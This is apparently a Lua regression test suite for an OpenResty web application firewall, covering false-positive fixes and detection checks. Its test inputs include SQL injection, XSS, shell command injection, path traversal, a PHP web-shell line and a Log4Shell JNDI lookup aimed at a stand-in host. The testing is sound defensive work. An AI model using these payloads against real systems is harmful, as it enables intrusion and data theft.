    local gql_body = '{"query":"{' .. table.concat(fields) .. '}"}'
    local t0 = os.clock()
    sem.inspect(gql_body, "/")
    local cost = os.clock() - t0
    check("P1-4 GraphQL 大 body 单次检测 < 100ms", cost < 0.1)

    -- header 全量检测由 access 集成用例覆盖；这里验证 Cookie/UA 值能命中
    check("P1-2 header Cookie 中的 XSS 可从语义层检出",
        sem.inspect("<script>alert(1)</script>", nil, {header = "cookie"}) ~= nil)
end

-- ==================== 误伤回归：三条正常业务请求（2026-11-05）====================
-- 现场：开启 WAF 后 POST /files（JSON 带图片 data URI）、POST /authorize
-- （Java HttpClient UA）、POST /upload（multipart 上传 jpg）全部 403。
-- 三个根因彼此独立，分别落在 bot 词表 / RCE 检测器 / 请求体采集三处。
-- 每条都要有反向对照，证明「误伤消失」不等于「把检测关掉」。
print("=== 误伤回归：正常业务请求 ===")
do
    local bot = require("waf.bot")
    local sem = require("waf.semantic")
    sem.set_level("balanced")
    sem.set_disabled_detectors(nil)

    -- 1. Java 业务客户端 UA 不再被当扫描器，明确的攻击工具仍拦
    local java_ua = "Apache-HttpClient/4.5.13 (Java/1.8.0_111)"
    check("Java HttpClient UA 不判扫描器", bot.classify(java_ua) == nil)
    check("裸 Java/1.x UA 不判扫描器", bot.classify("Java/1.8.0_111") == nil)
    check("Java 攻击链工具仍拦", bot.classify("ysoserial/PoC") == "bad")
    check("sqlmap 仍拦（词表收敛未误删）", bot.classify("sqlmap/1.5.2 #stable") == "bad")
    check("Go/Python 客户端仍按原策略拦",
        bot.classify("Go-http-client/1.1") == "bad" and bot.classify("python-requests/2.28.0") == "bad")

    -- 2. data URI 的 ;base64 是 MIME 声明，不是 shell 命令注入
    local data_json = '{"taskId":10,"token":"eyJhbGciOiJIUzI1NiJ9.abc",' ..
        '"image":"data:image/jpeg;base64,/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAA=="}'
    check("data:image/jpeg;base64 不判 RCE", not sem.detect_rce(data_json))
    check("整条 JSON 上传 body 放行",
        sem.inspect(data_json, "/api/v1/info-extraction/tasks/10/files") == nil)
    check("data:image/svg+xml;base64 不判 RCE",
        not sem.detect_rce("file=data:image/svg+xml;base64,PHN2Zz4="))
    check("真命令注入 ; base64 -d 仍拦", sem.detect_rce("?x=; base64 -d /etc/passwd"))
    check("data URI 后追加 ;id 仍拦", sem.detect_rce("data:image/jpeg;base64,AAAA;id"))

    -- header 全量扫描会读 UA；真实浏览器 UA 里的 ";" 不能触发语义误判
    check("真实浏览器 UA 走 header 扫描不误判",
        sem.inspect("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " ..
            "(KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36 Edg/156.0.0.0",
            nil, {header = "user_agent"}) == nil)
end

do
    local MP_B = "----WebKitFormBoundaryO3H9ExKdh8aeE2AR"
    -- 真实 JPEG/PNG 二进制：必然含 \0 与 0x01-0x08 / 0x0e-0x1f 控制字节
    local JPEG_BIN = "\255\216\255\224\0\16JFIF\0\1\1\0\0\1\0\1\0\0" ..
        string.rep("\137\80\78\71\13\10\26\10\0\0\0\13IHDR\0\0\1\244\0\0\1\140\8\6\0\0\0", 8)
    local FILE_HEAD = 'Content-Disposition: form-data; name="file"; ' ..
        'filename="0e701bc15c4114b93af587b8a204ecb6.jpg"\r\nContent-Type: image/jpeg'

    local function mp_body(head, content)
        return "--" .. MP_B .. "\r\n" .. head .. "\r\n\r\n" ..
               (content or JPEG_BIN) .. "\r\n--" .. MP_B .. "--\r\n"
    end
    local function post_mp(name, body, expect_block)
        access_scenario(name, site_with(nil), function()
            T.vars.remote_addr = "1.2.3.4"
            T.vars.uri = "/api/v1/assistant/upload"
            T.vars.request_uri = "/api/v1/assistant/upload"
            T.vars.query_string = nil
            T.vars.content_type = "multipart/form-data; boundary=" .. MP_B
            T.vars.http_user_agent = "Mozilla/5.0 Chrome"
            T.method = "POST"
            T.body = body
        end, function()
            if expect_block then return ngx.status == 403 and T.exited == 403 end
            return T.exited == nil and ngx.status ~= 403
        end)
    end

    -- 3. multipart 文件区二进制不再被判 LFI
    post_mp("正常 jpg 上传放行", mp_body(FILE_HEAD), false)
    post_mp("文件名 shell.php 仍拦",
        mp_body('Content-Disposition: form-data; name="file"; filename="shell.php"'), true)
    post_mp("文件区 <?php 仍拦",
        mp_body(FILE_HEAD, JPEG_BIN .. "<?php system($_GET[x]); ?>"), true)
    post_mp("普通表单字段带 SQLi 仍拦",
        mp_body('Content-Disposition: form-data; name="q"', "1' OR '1'='1"), true)
    post_mp("纯文本文件区带 SQLi 仍拦（无绕过）",
        mp_body('Content-Disposition: form-data; name="file"; filename="note.txt"', "1' OR '1'='1"), true)

    -- 现场另外两条请求走完整 access 链路。站点未导出 bot 配置时
    -- access.lua 走「无条件 classify」兜底分支，正是 Java UA 被拦的路径。
    access_scenario("JSON 图片 data URI 上传放行", site_with(nil), function()
        T.vars.remote_addr = "1.2.3.4"
        T.vars.uri = "/api/v1/info-extraction/tasks/10/files"
        T.vars.request_uri = "/api/v1/info-extraction/tasks/10/files"
        T.vars.query_string = nil
        T.vars.content_type = "application/json"
        T.vars.http_user_agent = "Mozilla/5.0 Chrome"
        T.method = "POST"
        T.body = '{"taskId":10,"image":"data:image/jpeg;base64,/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAA=="}'
    end, function()
        return T.exited == nil and ngx.status ~= 403
    end)

    access_scenario("Java HttpClient 授权接口放行", site_with(nil), function()
        T.vars.remote_addr = "1.2.3.4"
        T.vars.uri = "/api/v1/user/authorize"
        T.vars.request_uri = "/api/v1/user/authorize"
        T.vars.query_string = nil
        T.vars.content_type = "application/x-www-form-urlencoded"
        T.vars.http_user_agent = "Apache-HttpClient/4.5.13 (Java/1.8.0_111)"
        T.method = "POST"
        T.body = "username=foo"
    end, function()
        return T.exited == nil and ngx.status ~= 403
    end)

    access_scenario("bot 未配置时扫描器 UA 仍拦", site_with(nil), function()
        T.vars.remote_addr = "1.2.3.4"
        T.vars.uri = "/api/v1/user/authorize"
        T.vars.request_uri = "/api/v1/user/authorize"
        T.vars.query_string = nil
        T.vars.http_user_agent = "sqlmap/1.5#stable (https://sqlmap.org)"
        T.method = "POST"
        T.body = "username=foo"
    end, function()
        return ngx.status == 403 and T.exited == 403
    end)
end

-- ============ 误伤回归：multipart 普通字段含英文 and/or（2026-11-13）============
-- 现场：question="菲律宾的AFFIDAVIT OF SUPPORT AND GUARANTEE的公证怎么办理？" 与
-- conid=0 一起被判 sqli。multipart_text_parts 把 part 头部整行送检时，两个
-- name="..." 凑出「引号计数 >= 2 + 等号关系」，再加上字段值里的独立单词 and，
-- 正好命中 detect_sqli 的引号计数规则。修法是剥掉头部赋值的语法外壳。
print("=== 误伤回归：multipart 普通字段含 and/or ===")
do
    local MP_B = "----WebKitFormBoundary9A7hmBFxsyqt5ZJ1"
    local sem = require("waf.semantic")
    sem.set_level("balanced")
    sem.set_disabled_detectors(nil)

    local function multi_body(fields)
        local t = {}
        for _, f in ipairs(fields) do
            local head = 'Content-Disposition: form-data; name="' .. f[1] .. '"'
            if f[3] then head = head .. '; filename="' .. f[3] .. '"' end
            t[#t + 1] = "--" .. MP_B .. "\r\n" .. head .. "\r\n\r\n" .. f[2]
        end
        t[#t + 1] = "--" .. MP_B .. "--\r\n"
        return table.concat(t, "\r\n")
    end

    local function post_form(name, b, expect_block)
        access_scenario(name, site_with(nil), function()
            T.vars.remote_addr = "1.2.3.4"
            T.vars.uri = "/api/v1/assistant/chat"
            T.vars.request_uri = "/api/v1/assistant/chat"
            T.vars.query_string = nil
            T.vars.content_type = "multipart/form-data; boundary=" .. MP_B
            T.vars.http_user_agent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " ..
                "(KHTML, like Gecko) Chrome/84.0.4147.135 Safari/537.36"
            T.method = "POST"
            T.body = b
        end, function()
            if expect_block then return ngx.status == 403 and T.exited == 403 end
            return T.exited == nil and ngx.status ~= 403
        end)
    end

    local QUESTION = "菲律宾的AFFIDAVIT OF SUPPORT AND GUARANTEE的公证怎么办理？"
    post_form("现场请求：英文 AND 标题 + conid 放行",
        multi_body({{"question", QUESTION}, {"conid", "0"}}), false)
    post_form("普通英文 Tom and Jerry 放行",
        multi_body({{"q", "Tom and Jerry"}, {"page", "1"}}), false)
    post_form("普通英文 research or development 放行",
        multi_body({{"q", "research or development"}, {"page", "1"}}), false)
    post_form("三字段含 and 放行",
        multi_body({{"q", "A and B"}, {"page", "1"}, {"size", "20"}}), false)
    post_form("纯中文提问放行（对照）",
        multi_body({{"q", "公证怎么办理？"}, {"conid", "0"}}), false)
    post_form("字段名藏 SQLi 仍拦（无绕过）",
        multi_body({{"q' OR '1'='1", "hello"}, {"conid", "0"}}), true)
    post_form("字段值 SQLi 仍拦（无绕过）",
        multi_body({{"q", "1' OR '1'='1"}, {"conid", "0"}}), true)
    post_form("字段值 admin'-- 仍拦（无绕过）",
        multi_body({{"user", "admin'--"}, {"conid", "0"}}), true)
    post_form("filename 路径穿越仍拦（无绕过）",
        multi_body({{"file", "hello", "../../etc/passwd"}, {"conid", "0"}}), true)
    post_form("纯文本文件区 SQLi 仍拦（无绕过）",
        multi_body({{"file", "1' OR '1'='1", "note.txt"}}), true)

    -- 证明修复落在「请求体拼接」而不是把 SQLi 检测器改松：
    -- 手工拼出带两对引号 + 等号 + and 的串，检测器依然判 sqli。
    check("SQLi 检测器本身未放松（结构串仍判 sqli）",
        sem.detect_sqli('name="question" and x name="conid"') == true)

    -- ===== 2026-11-13 全量误伤审计追加 =====
    -- 1) 字段名恰好是 shell 命令名（id/ls/cat/...）。旧拼接留下
    --    "Content-Disposition: form-data; id"，被 meta_then_cmd 判成 RCE；
    --    且头部整行的引号 + 等号叠加英文 and 会判 SQLi。现在只送裸值。
    for _, fname in ipairs({"id", "ls", "cat", "env", "who", "set"}) do
        post_form("字段名 " .. fname .. " 不判 RCE/SQLi",
            multi_body({{fname, "0"}, {"content", "Hello and welcome"}}), false)
    end
    post_form("字段名 id + 英文 AND 组合放行",
        multi_body({{"id", "123"}, {"q", "Tom and Jerry"}, {"page", "1"}}), false)

    -- 2) 正常 SVG 是合法富文本，<svg> 标签本身不再无条件判 XSS；
    --    带事件属性 / 脚本的形态仍必须拦。
    check("正常 SVG 图标放行", sem.inspect(
        '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path d="M12 2L2 22h20z"/></svg>',
        "/api/v1/assistant/chat") == nil)
    check("内联 SVG 放行", sem.inspect(
        '<div><svg class="icon"><rect width="10" height="10"/></svg></div>',
        "/api/v1/assistant/chat") == nil)
    check("<svg onload=...> 仍拦", sem.detect_xss("<svg onload=alert(1)>"))
    check("<svg/onload=...> 仍拦", sem.detect_xss("<svg/onload=alert(1)>"))
    check("<svg><script> 仍拦", sem.detect_xss("<svg><script>alert(1)</script></svg>"))

    -- 3) ORDER BY 要求 SQL 上下文；纯英文 "sort order by 2 columns" 不判注入。
    --    生产 PCRE 候选比本机兜底宽得多，必须直接验检测器而不只看 inspect。
    check("正常英文 order by 2 不判 SQLi", not sem.detect_sqli("sort order by 2 columns"))
    check("正常英文 order by 3 不判 SQLi", not sem.detect_sqli("Please order by 3 items at most"))
    check("1' ORDER BY 10-- 仍拦", sem.detect_sqli("1' ORDER BY 10--"))
    check("id=1 ORDER BY 10 仍拦", sem.detect_sqli("id=1 ORDER BY 10"))
end


-- ===== 2026-11-13 多角度独立测试回归（4 路子智能体交叉确认） =====
-- A 正常业务误伤 / B 攻击检出与绕过 / C 完整链路 / D 控制面一致性。
-- 关键口径：本机兜底候选筛比生产 PCRE 窄，逐个直跑全部 detector 才是完整误报面。
do
    sem.set_level("balanced")
    sem.set_disabled_detectors(nil)
    local DETS = {}
    for k, f in pairs(sem) do
        if k:match("^detect_") and type(f) == "function" then DETS[#DETS + 1] = k end
    end
    local function any_detector(v)
        for _, k in ipairs(DETS) do
            local ok, hit = pcall(sem[k], v, "/api/v1/assistant/ask", v)
            if ok and hit then return k end
        end
        return nil
    end
    local function clean(name, v)
        local h = sem.inspect(v, "/api/v1/assistant/ask")
        check(name, h == nil and any_detector(v) == nil)
    end
    local function blocked(name, v)
        check(name, sem.inspect(v, "/api/v1/assistant/ask") ~= nil)
    end

    -- 1) 正常业务语料：此前会 100% 误判的 8 类根因
    clean("正常英文 order by 2? 放行", "Can you order by 2 columns and update the report?")
    clean("JSON order by 2? 放行", '{"q":"order by 2?"}')
    clean("sort order by 2 columns 放行", "sort order by 2 columns")
    clean("Please order by 3 items 放行", "Please order by 3 items at most")
    clean("believe it or not 放行", "believe it or not")
    clean("whether or not 放行", "whether or not to update the profile")
    clean("delete ... from ... 英文句子放行", "please delete the old file from the archive")
    clean("insert ... into ... 英文句子放行", "please insert the coin into the slot")
    clean("update the set of options 放行", "update the set of available options")
    clean("${user.name} 模板占位符放行", "Hello ${user.name}, welcome")
    clean("${server.port} 配置占位符放行", "server.port=${server.port}")
    clean("Markdown python 代码围栏放行", "```python\nprint(1)\n```")
    clean("Markdown bash 代码围栏放行", "```bash\necho hello\n```")
    clean("Cookie 多字段 ; id= 放行", "session=abc123; id=1001; theme=dark")
    clean("form ; id= 放行", "note=hello; id=42&action=save")
    clean("Referer matrix 参数 ;id= 放行", "https://example.com/path;id=123?order=2")
    clean("正常 SVG 图标放行", '<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>')
    clean("正常 <use #icon> 放行", '<svg><use xlink:href="#icon-warning"/></svg>')
    clean("data URI 图片放行", '{"image":"data:image/jpeg;base64,/9j/4AAQSkZJRgABAQ=="}')

    -- 2) 攻击对照：修误伤不能削弱真实攻击检出
    blocked("裸值 1 ORDER BY 10 仍拦", "1 ORDER BY 10")
    blocked("URL 编码 ORDER BY 仍拦", "%31%20ORDER%20BY%2010")
    blocked("双重编码 ORDER BY 仍拦", "%2531%2520ORDER%2520BY%252010")
    check("1' ORDER BY 10-- 仍拦", sem.detect_sqli("1' ORDER BY 10--"))
    check("id=1 ORDER BY 10 仍拦", sem.detect_sqli("id=1 ORDER BY 10"))
    check("INSERT INTO 注入仍拦", sem.detect_sqli("INSERT INTO users VALUES(1)"))
    check("DELETE FROM 注入仍拦", sem.detect_sqli("DELETE FROM users WHERE id=1"))
    check("UPDATE SET 注入仍拦", sem.detect_sqli("UPDATE users SET role='admin'"))
    check("1 OR true-- 仍拦", sem.detect_sqli("1 OR true--"))
    check("1 OR NOT 1=0 仍拦", sem.detect_sqli("1 OR NOT 1=0"))
    check("id=1 AND false# 仍拦", sem.detect_sqli("id=1 AND false#"))
    check("经典 ' OR '1'='1 仍拦", sem.detect_sqli("x=' OR '1'='1"))
    check("${7*7} SSTI 仍拦", sem.detect_ssti("${7*7}"))
    check("${jndi:} Log4Shell 仍拦", sem.detect_log4shell("${jndi:ldap://example.invalid/a}"))
    check("<svg onload> XSS 仍拦", sem.detect_xss("<svg onload=alert(1)>"))
    check("<animate onbegin> XSS 仍拦", sem.detect_xss("<svg><animate onbegin=alert(1) attributeName=x dur=1s>"))
    check("<set onbegin> XSS 仍拦", sem.detect_xss("<svg><set onbegin=alert(1) attributeName=x to=1/>"))
    check("<animateTransform onrepeat> XSS 仍拦", sem.detect_xss("<svg><animateTransform onrepeat=alert(1)/>"))
    check("<use data:svg> XSS 仍拦", sem.detect_xss('<svg><use xlink:href="data:image/svg+xml;base64,PHN2Zz4="/></svg>'))
    check("<script> XSS 仍拦", sem.detect_xss("<script>alert(1)</script>"))
    check("; cat /etc/passwd 仍拦", sem.detect_rce("x=1; cat /etc/passwd"))
    check("; id 仍拦", sem.detect_rce("x=1; id"))
    check("&& whoami 仍拦", sem.detect_rce("x=1 && whoami"))
    check("| id 仍拦", sem.detect_rce("x=1 | id"))
    check("; base64 -d 注入仍拦", sem.detect_rce("?x=; base64 -d /etc/passwd"))
    check("sqlmap UA 仍拦", bot.classify("sqlmap/1.5.2 #stable") == "bad")

    -- 3) 正常客户端库 UA（注释已声明保护 OkHttp，词表却仍列 okhttp）
    check("okhttp UA 放行", bot.classify("okhttp/4.9.3") == nil)
    check("axios UA 放行", bot.classify("axios/1.6.2") == nil)
    check("node-fetch UA 放行", bot.classify("node-fetch/2.7.0") == nil)
    check("guzzlehttp UA 放行", bot.classify("guzzlehttp/7") == nil)

    -- 4) multipart 头部裸值解析：不能因修误伤丢掉字段名/文件名里的 payload
    local dir = (arg and arg[0] or ""):match("^(.*[/\\])") or ""
    local af = assert(io.open(dir .. "access.lua"))
    local asrc = af:read("*a"); af:close()
    local ssrc = assert(asrc:match("(local function strip_header_assign%(head%).-\nend)\n"), "strip fn")
    local msrc = assert(asrc:match("(local function multipart_text_parts%(body%).-\nend)\n"), "mp fn")
    local join = assert(loadstring(ssrc .. "\n" .. msrc .. "\nreturn multipart_text_parts"))()
    local function mp(field, value)
        return "------BND\r\n" .. field .. "\r\n\r\n" .. value .. "\r\n------BND--\r\n"
    end
    clean("字段名 id + 英文 and 放行", join(mp('Content-Disposition: form-data; name="id"', "Tom and Jerry")))
    check("无引号字段名藏 SQLi 仍拦", sem.inspect(join(mp("Content-Disposition: form-data; name=1' OR '1'='1", "x")), "/api/v1/upload") ~= nil)
    check("字段名值内引号藏 SQLi 仍拦", sem.inspect(join(mp('Content-Disposition: form-data; name="a" OR "1"="1', "x")), "/api/v1/upload") ~= nil)
    check("字段名 ;id 仍拦", sem.inspect(join(mp('Content-Disposition: form-data; name=";id"', "x")), "/api/v1/upload") ~= nil)
    -- detect_upload 在真实链路里吃的是原始 body（文件名扩展名在结构上），不是拼接串
    check("filename x;id.php 仍拦", sem.detect_upload(mp('Content-Disposition: form-data; name="f"; filename="x;id.php"', "x")))
    check("filename 路径穿越仍拦", sem.inspect(join(mp('Content-Disposition: form-data; name="f"; filename="../../etc/passwd"', "x")), "/api/v1/upload") ~= nil)
end

-- ==================== 2026-11-12 数据面缺陷回归（P3-5 / P3-6 / P2-1 / P2-11 / P3-2 / P3-3） ====================
print("=== 2026-11-12 数据面缺陷回归 ===")

-- P3-6：cc.challenge_passed 死代码已删除（判断标准与 challenge.lua 矛盾）。
do
    local cc = require("waf.cc")
    check("P3-6 cc.challenge_passed 死代码已删除", cc.challenge_passed == nil)
end

-- P3-5：签发侧为标准 base64（含 '+' '/'），旧正则不接受，约半数合法
-- cookie 首次解析即失败。测试 stub 的 encode_base64 把非 %w 替换成 '_'，
-- 掩盖了此问题，这里临时覆盖成标准 base64 字符集的输出。
do
    local saved_b64 = ngx.encode_base64
    ngx.encode_base64 = function(value, no_padding)
        return "a+b/c+d/e+f" -- 标准 base64，含 '+' 和 '/'
    end
    reset_state()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.http_user_agent = "browser"
    T.vars.waf_challenge_secret = "test-secret"
    local challenge = require("waf.challenge")
    pcall(function() challenge.respond() end)
    local signed_cookie = T.resp_headers
        and tostring(T.resp_headers["Set-Cookie"]):match("waf_challenge=([^;]+)")
    check("P3-5 签发的 cookie 含标准 base64 字符 + /",
        signed_cookie ~= nil
        and signed_cookie:find("+", 1, true) ~= nil
        and signed_cookie:find("/", 1, true) ~= nil)
    T.vars.cookie_waf_challenge = signed_cookie
    check("P3-5 含 + / 的签名能通过 passed()", challenge.passed() == true)
    T.vars.cookie_waf_challenge = tostring(math.floor(T.now) - 1) .. ".a+b/c"
    check("P3-5 过期 token 仍拒绝", challenge.passed() == false)
    T.vars.cookie_waf_challenge = signed_cookie:gsub("%+", "Z", 1)
    check("P3-5 篡改签名仍拒绝", challenge.passed() == false)
    ngx.encode_base64 = saved_b64
end

-- P2-1：站点 log（仅监控）不应短路，否则全局 IP deny 黑名单失效。
rules_scenario("P2-1 站点 log 不屏蔽全局 IP deny", {
    global = {rules = {{id = 1, name = "g-deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}}},
    sites = {["1"] = {rules = {{id = 2, name = "s-log", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "g-deny" end)

rules_scenario("P2-1 站点 log 遇全局 allow 时仍放行", {
    global = {rules = {{id = 1, name = "g-allow", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true}}},
    sites = {["1"] = {rules = {{id = 2, name = "s-log", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "allow" and res.rule.name == "g-allow" end)

rules_scenario("P2-1 无全局规则时站点 log 原样返回", {
    global = {rules = {}},
    sites = {["1"] = {rules = {{id = 2, name = "s-log", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "log", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "log" and res.rule.name == "s-log" end)

-- 站点 allow/deny 仍短路覆盖全局（保持原行为）。
rules_scenario("P2-1 站点 deny 仍覆盖全局 allow", {
    global = {rules = {{id = 1, name = "g-allow", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true}}},
    sites = {["1"] = {rules = {{id = 2, name = "s-deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "deny" and res.rule.name == "s-deny" end)

rules_scenario("P2-1 站点 allow 仍覆盖全局 deny", {
    global = {rules = {{id = 1, name = "g-deny", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "deny", enabled = true}}},
    sites = {["1"] = {rules = {{id = 2, name = "s-allow", priority = 10, match_type = "ip", match_value = "1.2.3.4", match_op = "exact", action = "allow", enabled = true}}}},
}, base_dims, function(res) return res and res.action == "allow" and res.rule.name == "s-allow" end)

-- P3-2 / P3-3：非法 regex / expr 规则仍不命中、不报错。
rules_scenario("P3-2 非法 regex 仍不命中", {global = {rules = {
    {id = 1, name = "r-bad", priority = 10, match_type = "path", match_value = "(unclosed", match_op = "regex", action = "deny", enabled = true},
}}}, base_dims, function(res) return res == nil end)
rules_scenario("P3-3 非法 expr 仍不命中", {global = {rules = {
    {id = 1, name = "e-bad", priority = 10, match_type = "expr", match_value = 'ip frobnicate "x"', match_op = "exact", action = "deny", enabled = true},
}}}, base_dims, function(res) return res == nil end)

do
    -- 告警去重：同一条非法表达式连续求值多次，只产生一条 WARN，且不抛错。
    reset_state()
    reset_modules()
    local expr = require("waf.expr")
    local dims = {ip = "1.2.3.4", path = "/", method = "GET", ua = "", referer = "", cookie = ""}
    local log_calls = 0
    local saved_log = ngx.log
    ngx.log = function() log_calls = log_calls + 1 end
    local all_ok = true
    for i = 1, 5 do
        local ok, res = pcall(expr.eval, 'ip frobnicate "x"', dims)
        all_ok = all_ok and ok and res == false
    end
    ngx.log = saved_log
    check("P3-3 非法 expr 求值不抛错且仍不命中", all_ok == true)
    check("P3-3 非法 expr 告警去重（多次仅一条 WARN）", log_calls == 1)
end

-- P2-11：写盘失败不删队列项、不推进游标，下一轮重试不丢事件。
do
    reset_state()
    reset_modules()
    T.vars.waf_site_id = "1"
    T.vars.waf_log_path = "/tmp/waf_test_events.log"
    os.remove("/tmp/waf_test_events.log")
    local waflog = require("waf.waflog")
    local dict = ngx.shared.waf_log_dict

    local real_open = io.open
    local failing = {
        write = function() return nil, "simulated disk full" end,
        close = function() return false, "simulated close failure" end,
    }
    io.open = function(p, mode)
        if mode == "a" then return failing end
        return real_open(p, mode)
    end

    local ok = waflog.emit({websiteId = 1, attackType = "sqli", action = "deny", ip = "1.2.3.4"})
    check("P2-11 写失败时 emit 入队/排程成功", ok == true)
    check("P2-11 写失败不推进游标", (tonumber(dict:get("waf:log:cursor")) or 0) == 0)
    check("P2-11 写失败不删队列项", dict:get("waf:log:1") ~= nil)
    check("P2-11 写失败清除排程标记以便重试", dict:get("waf:log:scheduled") == nil)
    local f0 = real_open("/tmp/waf_test_events.log", "r")
    check("P2-11 写失败未写入半截日志", f0 == nil or f0:read("*l") == nil)
    if f0 then f0:close() end

    -- 恢复真实 io.open，再 emit 会重新排程 flush，从同一 cursor 整批重跑。
    io.open = real_open
    waflog.emit({websiteId = 1, attackType = "xss", action = "deny", ip = "5.6.7.8"})
    local f = real_open("/tmp/waf_test_events.log", "r")
    local n, first = 0, nil
    if f then
        for line in f:lines() do n = n + 1; if n == 1 then first = line end end
        f:close()
    end
    check("P2-11 重试后两条事件都落盘", n == 2)
    check("P2-11 重试后游标推进到 2", tonumber(dict:get("waf:log:cursor")) == 2)
    check("P2-11 重试后清空队列项", dict:get("waf:log:1") == nil and dict:get("waf:log:2") == nil)
    local first_evt = first and json.decode(first)
    check("P2-11 写失败那次的事件确已补写", first_evt ~= nil and first_evt.attackType == "sqli")
    io.open = real_open
end

-- ==================== 2026-11-28 第三轮：CC 挑战后计数 / 生产 PCRE 分支 ====================

-- P2-2：挑战通过后仍计数，只放大阈值。
-- 旧实现 access.lua 用 `not challenge.passed()` 整体跳过 CC：脚本请求一次
-- 拿到 cookie 就能免检一小时。这里验证 cc.check 的放宽语义。
do
    reset_state()
    T.vars.remote_addr = "1.2.3.4"
    local cc_mod = require("waf.cc")
    local conf = {limit = 3, window = 60, action = "deny"}
    check("P2-2 CC 第1次放行", cc_mod.check(conf) == nil)
    check("P2-2 CC 第2次放行", cc_mod.check(conf) == nil)
    check("P2-2 CC 第3次放行", cc_mod.check(conf) == nil)
    check("P2-2 CC 第4次拒绝", cc_mod.check(conf) == "deny")

    reset_state()
    T.vars.remote_addr = "1.2.3.4"
    local last
    for _ = 1, 30 do last = cc_mod.check(conf, 10) end
    check("P2-2 挑战通过后 30 次仍放行（阈值放大 10 倍）", last == nil)
    check("P2-2 挑战通过后第 31 次拒绝", cc_mod.check(conf, 10) == "deny")
end

-- P3-1：ngx.re 生产候选筛分支。
-- 默认不安装 ngx.re（既有断言全部走 Lua 兜底分支）；这里临时挂一个
-- Lua pattern 近似实现，只验证「生产分支被进入且热路径不抛错」。
-- 语义不等价（PCRE 的 \b / 非贪婪 / 完整字符类无法映射），真实 PCRE
-- 行为由 e2e_smoke.sh 在 OpenResty 里验证。
do
    reset_state()
    local re_calls = 0
    ngx.re = {
        find = function(subject, pattern)
            re_calls = re_calls + 1
            local p = pattern
            p = p:gsub("%(%?:", "(")
            p = p:gsub("\\d", "%%d"):gsub("\\w", "%%w"):gsub("\\s", "%%s")
            local ok, from = pcall(string.find, subject, p)
            if ok and from then return from, from end
            return nil
        end,
    }
    local sem = require("waf.semantic")
    local ok = pcall(function() sem.detect_exposure("/actuator/env") end)
    check("P3-1 ngx.re 存在时生产候选筛不抛错", ok == true)
    check("P3-1 生产候选筛分支确实被调用", re_calls > 0)
    -- 单测里恢复为「未安装」，避免影响后续用例
    ngx.re = nil
end

-- ==================== 2026-11-28 第四轮：字典拆分 / 降级 / fail-closed ====================

-- CC 共享字典不可用（未声明 / 满 / incr 异常）时，不再整体放行，
-- 改为 worker 本地有界计数，超限照常处置。
do
    reset_state()
    reset_modules()
    T.vars.remote_addr = "10.9.9.9"
    ngx.shared.waf_cc_dict = nil
    ngx.shared.waf_dict = nil
    local cc_mod = require("waf.cc")
    local conf = {limit = 3, window = 60, action = "deny"}
    local allowed = 0
    for _ = 1, 3 do
        if cc_mod.check(conf) == nil then allowed = allowed + 1 end
    end
    check("F1 无共享字典时前 N 次仍放行（降级计数）", allowed == 3)
    check("F1 无共享字典时超限仍拦截", cc_mod.check(conf) == "deny")
end

-- 日志队列字典不可用时，事件直接落盘而不是丢弃。
do
    reset_state()
    reset_modules()
    T.vars.waf_log_path = "/tmp/waf_test_fallback.log"
    os.remove("/tmp/waf_test_fallback.log")
    ngx.shared.waf_log_dict = nil
    ngx.shared.waf_dict = nil
    local waflog = require("waf.waflog")
    local ok = waflog.emit({websiteId = 1, attackType = "fallback_marker", action = "deny", ip = "1.2.3.4"})
    check("F2 队列不可用时 emit 仍成功", ok == true)
    local fh = io.open("/tmp/waf_test_fallback.log", "r")
    local line = fh and fh:read("*l")
    if fh then fh:close() end
    local evt = line and json.decode(line)
    check("F2 事件直接落盘且内容完整", evt ~= nil and evt.attackType == "fallback_marker")
    os.remove("/tmp/waf_test_fallback.log")
end

-- rules.json 存在但损坏：没有可用快照时必须 503，而不是把全部流量放行。
do
    reset_state()
    reset_modules()
    local fh = assert(io.open(RULES_FILE, "w"))
    fh:write("{not json")
    fh:close()
    T.vars.waf_rules_path = RULES_FILE
    T.vars.waf_site_id = "1"
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/"
    T.vars.request_uri = "/"
    local access = package.loaded["waf.access"]
    run(function() access.run() end)
    check("F3 规则损坏且无快照时返回 503", ngx.status == 503)
end

-- 规则文件不存在（尚未导出）仍按「未启用」正常放行，不能误判成故障。
do
    reset_state()
    reset_modules()
    T.vars.waf_rules_path = "/tmp/waf_test_missing_rules.json"
    T.vars.waf_site_id = "1"
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/"
    T.vars.request_uri = "/"
    local access = package.loaded["waf.access"]
    run(function() access.run() end)
    check("F4 规则文件不存在时正常放行", ngx.status == nil)
end

-- ==================== 2026-11-28 第五轮：redirect 动作 ====================

local function redirect_rule(target)
    return {id = 7, name = "to-login", priority = 10, match_type = "path",
            match_value = "/go", match_op = "exact", action = "redirect",
            enabled = true, redirect_url = target}
end

access_scenario("redirect 命中返回 302", {global = {rules = {redirect_rule("https://example.com/login")}}}, function()
    T.vars.remote_addr = "1.2.3.4"
    T.vars.uri = "/go"
    T.vars.request_uri = "/go"
end, function()
    return ngx.status == 302 and T.exited == 302
        and T.resp_headers and T.resp_headers.location == "https://example.com/login"
end)

